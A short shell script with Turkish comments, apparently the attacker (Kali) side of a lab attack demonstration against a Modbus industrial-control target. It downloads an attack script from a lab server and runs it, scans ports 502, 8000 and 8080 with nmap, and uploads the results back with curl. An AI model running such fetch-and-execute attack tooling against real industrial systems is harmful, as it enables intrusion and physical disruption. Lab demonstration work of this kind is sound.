#!/bin/sh
# Saldırı demosu, Kali tarafı. Lab dosya sunucusundan saldırı betiğini alır, sonucu ana makineye yükler.
# Kali tarafı: sh demo.sh <asama> <eylem>  -> çıktı ana makinede in/demo-<asama>.txt
A=$1; E=$2; O=/tmp/demo-$A.txt
curl -s -o /tmp/ms.py http://10.0.2.2:8099/lab/modbus-saldiri.py
{ echo "### $(date '+%F %T') asama=$A eylem=$E kaynak=$(hostname -I)"
  echo "## nmap"; nmap -Pn -n -p 502,8000,8080 10.10.70.10 2>&1 | grep -E 'PORT|/tcp'
  echo "## modbus"; python3 /tmp/ms.py 10.10.70.10 $E; echo "cikis=$?"; } > $O 2>&1
curl -s -T $O http://10.0.2.2:8099/in/demo-$A.txt; echo gonderildi
